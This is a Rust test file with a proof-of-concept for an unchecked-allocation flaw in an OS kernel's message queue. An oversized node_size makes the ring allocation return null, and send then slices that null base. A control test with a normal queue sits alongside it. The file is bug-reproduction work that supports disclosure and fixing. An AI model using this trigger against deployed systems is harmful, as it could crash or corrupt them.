// MessageQueue::new uses BoxedRingBuffer::new -> Storage::from_layout,
// which does not check the allocation result. A failed allocation therefore
// leaves a null ring base with a non-zero length, and send slices it.
//
// The PoC makes the ring allocation fail with an oversized node_size, a legal
// argument of the safe `pub fn new`; total_size then exceeds the whole buddy
// pool, so KernelAllocator::alloc returns null without aborting. The same null
// base results from an exhausted heap.
extern crate alloc;
use blueos_test_macro::test;
use crate::{
    sync::mqueue::{MessageQueue, SendMode},
    time::Tick,
};

#[test]
fn poc1_null_ring_send() {
    let node_size = 0x1000_0000usize;
    let mq = MessageQueue::new(node_size, 1, core::ptr::null_mut())
        .expect("new must return Some even when the ring allocation fails");
    semihosting::println!(
        "REPRO evidence node_size=0x{:x} total_size=0x{:x}",
        node_size,
        node_size + 8
    );
    semihosting::println!("REPRO trigger");
    mq.init();
    let r = mq.send(&[0u8; 8], 8, Tick(0), SendMode::Normal);
    semihosting::println!("REPRO after send_ok={}", r.is_ok());
    drop(mq);
}

// Control: a node size whose ring allocation succeeds.
#[test]
fn control1_normal_queue() {
    let mq = MessageQueue::new(8, 1, core::ptr::null_mut()).expect("queue");
    semihosting::println!("REPRO evidence node_size=0x8 total_size=0x10");
    semihosting::println!("REPRO control trigger");
    mq.init();
    let r = mq.send(&[0u8; 8], 8, Tick(0), SendMode::Normal);
    semihosting::println!("REPRO control ok send_ok={}", r.is_ok());
    drop(mq);
}
